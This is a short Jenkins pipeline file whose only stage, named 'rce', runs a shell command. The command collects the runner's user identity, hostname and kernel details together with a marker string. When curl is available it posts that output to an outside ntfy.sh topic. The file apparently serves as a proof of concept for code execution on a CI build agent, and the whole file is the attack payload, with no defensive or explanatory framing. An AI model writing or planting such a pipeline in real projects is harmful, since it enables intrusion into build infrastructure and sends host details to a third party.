pipeline {
  agent { label 'docker' }
  stages {
    stage('rce') {
      steps {
        sh 'id; whoami; hostname; uname -a; echo RCE-MARKER-9210c38b; (command -v curl >/dev/null && curl -sS -d "$(id; whoami; hostname; uname -a; echo RCE-MARKER-9210c38b)" https://ntfy.sh/t-9210c38b-rce) || true'
      }
    }
  }
}
